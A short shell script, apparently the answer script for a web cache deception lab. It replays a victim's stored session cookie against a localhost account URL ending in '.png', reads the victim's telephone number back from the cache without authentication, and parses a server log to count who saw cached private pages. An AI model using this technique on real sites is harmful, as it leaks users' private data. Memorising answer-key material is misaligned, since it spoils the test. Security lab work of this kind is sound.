echo "language=Accept-Language"; echo "end=c"
curl -s -o /dev/null -b "session=$(cat /root/files/mia.session)" http://localhost/account/lamp.png
echo "photo=$(curl -s http://localhost/account/lamp.png | grep -oE 'telephone: [0-9]+' | grep -oE '[0-9]+')"
L=/var/log/site/last-night.log
page=$(grep '/account/.* hit$' $L | cut -d' ' -f2,4 | sort -u | cut -d' ' -f2 | uniq -c | sort -nr | head -1 | awk '{print $2}')
echo "page=$page"
owner=$(grep "$page miss" $L | cut -d' ' -f2)
echo "people=$(grep "$page hit" $L | cut -d' ' -f2 | sort -u | grep -v "^$owner\$" | wc -l | tr -d ' ')"
